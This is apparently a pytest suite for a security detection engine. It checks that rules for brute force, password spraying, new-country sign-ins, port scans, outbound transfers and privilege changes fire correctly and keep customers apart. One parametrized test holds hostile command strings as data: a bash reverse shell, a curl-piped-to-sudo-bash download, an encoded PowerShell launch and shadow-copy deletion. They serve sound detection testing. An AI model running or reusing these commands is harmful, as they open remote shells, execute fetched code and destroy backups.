"""Each rule runs through the real pipeline and database, with a case that fires and one that does not."""

import pytest
from sqlalchemy import text

from aegis.mitre import catalog
from aegis.rules import RULES, validate_params

from .conftest import NOW, A, B, at, signin


def record(minutes=0.0, **fields):
    return {"timestamp": at(minutes).isoformat(), "host": "web-01", **fields}


@pytest.fixture(autouse=True)
def quiet_hours(setting, sources):
    """The out-of-hours rule depends on the clock, so it is off unless a test turns it on."""
    for org in (A, B):
        setting("AUTH-006", enabled=False, org=org)


def test_brute_force_fires_at_the_threshold(feed, fired):
    feed("json", [signin(False, -7 + i) for i in range(7)])
    assert fired() == []
    feed("json", [signin(False, 0)])
    row, = fired(full=True)
    assert row["rule_code"] == "AUTH-001" and len(row["event_ids"]) == 8 and row["techniques"] == ["T1110.001"] and "8 times" in row["explanation"]


def test_slow_failures_do_not_fire(feed, fired):
    feed("json", [signin(False, -200 + 10 * i) for i in range(20)])
    assert fired() == []


def test_a_burst_becomes_one_detection(feed, fired):
    feed("json", [signin(False, -9 + i * 0.4) for i in range(20)])
    row, = fired(full=True)
    assert len(row["event_ids"]) == 20


def test_repeated_failures_need_several_sources(feed, fired):
    feed("json", [signin(False, -6 + i, ip="198.51.100.1") for i in range(6)])
    assert fired() == []
    feed("json", [signin(False, 0, ip="198.51.100.2")])
    assert fired() == ["AUTH-002"]


def test_password_spray(feed, fired):
    feed("json", [signin(False, -6 + i, user=f"user{i}") for i in range(6)])
    assert fired() == ["AUTH-003"]


def test_success_after_failures(feed, fired):
    feed("json", [signin(True, -60)])
    assert fired() == []
    feed("json", [signin(False, -6 + i) for i in range(5)] + [signin(True, 0)])
    row, = fired(full=True)
    assert (row["rule_code"], row["severity"]) == ("AUTH-004", "critical")


def hourly(counts, user="ravi", **extra):
    """counts[0] sign-ins in the current hour, counts[1] in the hour before, and so on."""
    return [signin(True, -60 * h - 1 - i * 50 / max(n, 1), user=user, **extra) for h, n in enumerate(counts) for i in range(n)]


def test_sign_in_rate_far_above_usual(feed, fired):
    feed("json", hourly([30, *[1, 2, 3] * 8]))
    row, = fired(full=True)
    assert row["rule_code"] == "AUTH-007" and row["evidence"] == {"sign_ins": 30, "usual": 2, "score": 18.9, "hours_compared": 24}
    assert len(row["event_ids"]) >= 30 and "30 times within an hour" in row["explanation"]


@pytest.mark.parametrize("counts", [[30, *[1, 2, 3] * 5], [9, *[1] * 24], [40, *[20, 30, 40] * 8], [22, *[20] * 24]],
                         ids=["still learning", "below the minimum", "a busy account", "a steady account"])
def test_ordinary_sign_in_rates(feed, fired, counts):
    feed("json", hourly(counts))
    assert "AUTH-007" not in fired()


def test_one_earlier_attack_does_not_hide_the_next(feed, fired):
    feed("json", hourly([30, 500, *[1, 2, 3] * 8]))
    assert "AUTH-007" in fired()


def daily(counts, size=1000, user="ravi", **extra):
    return [record(-1440 * d - 1 - i, category="file", action="read", outcome="success", user=user, bytes_out=size, **extra) for d, n in enumerate(counts) for i in range(n)]


def test_unusual_data_access(feed, fired):
    feed("json", daily([400, 20, 30, 25, 20, 40, 30]))
    row, = fired(full=True)
    assert row["rule_code"] == "DATA-001" and row["evidence"]["records"]["now"] == 400 and "megabytes" not in row["evidence"]


def test_unusual_data_volume(feed, fired):
    feed("json", daily([0, 5, 5, 5, 5, 5, 5], size=2_000_000) + daily([5], size=300_000_000))
    row, = fired(full=True)
    assert row["evidence"]["megabytes"]["now"] == 1500 and "1,500 MB" in row["explanation"]


@pytest.mark.parametrize("counts", [[400, 20, 30, 25], [90, 2, 2, 2, 2, 2, 2], [300, 200, 250, 300, 200, 300, 250]], ids=["still learning", "below the minimum", "a heavy user"])
def test_ordinary_data_access(feed, fired, counts):
    feed("json", daily(counts))
    assert fired() == []


def test_statistics_never_mix_customers_or_people(feed, fired):
    feed("json", hourly([0, *[1, 2, 3] * 8]) + daily([0, 20, 30, 25, 20, 40, 30]), org=A)
    feed("json", hourly([30]) + daily([400]), org=B)
    feed("json", hourly([30], user="meera") + daily([400], user="meera"), org=A)
    assert (fired(A), fired(B)) == ([], [])


def test_new_country_needs_history(feed, fired):
    feed("json", [signin(True, -500, country="BR")])
    assert fired() == []
    feed("json", [signin(True, -400 + i, country="IN") for i in range(5)] + [signin(True, -5, country="IN")])
    assert fired() == []
    feed("json", [signin(True, 0, country="NL")])
    assert fired() == ["AUTH-005"]


def test_blocked_country_needs_no_history(feed, fired, setting):
    setting("AUTH-005", blocked_countries=["KP"])
    feed("json", [signin(True, 0, country="KP")])
    assert fired(full=True)[0]["severity"] == "critical"


@pytest.mark.parametrize(("start", "end", "fires"), [(0, 0, False), (-1, 0, True), (0, 1, False)])
def test_unusual_time(feed, fired, setting, start, end, fires):
    setting("AUTH-006", start_hour=(NOW.hour + start) % 24, end_hour=(NOW.hour + end) % 24, timezone="UTC", weekends_normal=1)
    feed("json", [signin(True, 0)])
    assert ("AUTH-006" in fired()) is fires


def test_port_scan(feed, fired):
    def probe(ports, ip):
        return [record(-1 + i / 100, category="network", src_ip=ip, dst_ip="10.0.0.4", dst_port=p) for i, p in enumerate(ports)]
    feed("json", probe([443] * 60, "198.51.100.8"))
    assert fired() == []
    feed("json", probe(range(20, 40), "198.51.100.9"))
    assert fired(full=True)[0]["evidence"]["port_count"] == 20


def test_outbound_volume_and_ports(feed, fired):
    def out(minutes, size, ip="203.0.113.9", port=443):
        return record(minutes, category="network", action="connection", dst_ip=ip, dst_port=port, bytes_out=size)
    feed("json", [out(-3, 400_000_000), out(-2, 900_000_000, ip="10.0.0.9")])
    assert fired() == []
    feed("json", [out(0, 200_000_000)])
    assert fired(full=True)[0]["evidence"]["bytes"] == 600_000_000
    feed("json", [out(0, 10, ip="203.0.113.10", port=4444)])
    assert len(fired(full=True)) == 2


def test_privileged_groups(feed, fired):
    feed("linux", [f"{at().isoformat()} web-01 usermod[1]: add 'ravi' to group 'games'"])
    assert fired() == []
    feed("linux", [f"{at().isoformat()} web-01 usermod[1]: add 'ravi' to group 'sudo'"])
    assert fired() == ["PRIV-001"]


@pytest.mark.parametrize(("command", "technique"), [
    ("powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A", "T1059.001"), ("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "T1059.004"),
    ("curl -s http://203.0.113.9/x.sh | sudo bash", "T1105"), ("vssadmin.exe delete shadows /all", "T1490")])
def test_suspicious_commands(feed, fired, command, technique):
    feed("json", [record(category="process", action="process_start", command=command)])
    assert fired(full=True)[0]["techniques"] == [technique]


@pytest.mark.parametrize("command", ["powershell.exe -ExecutionPolicy Bypass -File deploy.ps1", "curl -o out.json https://example.com/a", "nc -zv db 5432", "bash /opt/backup.sh | tee log"])
def test_ordinary_commands_do_not_fire(feed, fired, command):
    feed("json", [record(category="process", action="process_start", command=command)])
    assert fired() == []


def test_settings_apply_only_to_their_organization(feed, fired, setting):
    setting("AUTH-001", threshold=3)
    three = [signin(False, -3 + i) for i in range(3)]
    feed("json", three, org=A)
    feed("json", three, org=B)
    assert (fired(A), fired(B)) == (["AUTH-001"], [])


def test_two_organizations_never_add_up(feed, fired):
    """Seven failures in A and one in B, from the same address: neither reaches eight."""
    feed("json", [signin(False, -7 + i) for i in range(7)], org=A)
    feed("json", [signin(False, 0)], org=B)
    assert (fired(A), fired(B)) == ([], [])


def test_another_customers_history_does_not_count(feed, fired):
    feed("json", [signin(True, -400 + i, country="IN") for i in range(8)], org=A)
    feed("json", [signin(True, 0, country="NL")], org=B)
    assert fired(B) == []


def test_suppression_silences_only_its_target(feed, fired, setting, admin):
    setting("AUTH-001")
    with admin.begin() as c:
        c.execute(text("INSERT INTO detection_suppressions (organization_id, rule_code, field, value, reason) VALUES (:o, 'AUTH-001', 'source_ip', '198.51.100.9', 'our scanner')"), {"o": A})
    feed("json", [signin(False, -8 + i) for i in range(8)])
    assert fired() == []
    feed("json", [signin(False, -8 + i, user="other", ip="198.51.100.10") for i in range(8)])
    assert fired() == ["AUTH-001"]


def test_late_logs_are_judged_by_their_own_time(feed, fired):
    feed("json", [signin(False, 0)])
    feed("json", [signin(False, -60 + i * 0.1) for i in range(7)])
    assert fired() == []


def test_every_rule_maps_to_a_known_technique():
    for rule in RULES.values():
        assert rule.techniques and rule.false_positives and all(t in catalog()["techniques"] for t in rule.techniques)


@pytest.mark.parametrize("values", [{"threshold": 0}, {"threshold": "8"}, {"threshold": True}, {"nope": 1}])
def test_bad_settings_are_refused(values):
    with pytest.raises(ValueError):
        validate_params(RULES["AUTH-001"], values)
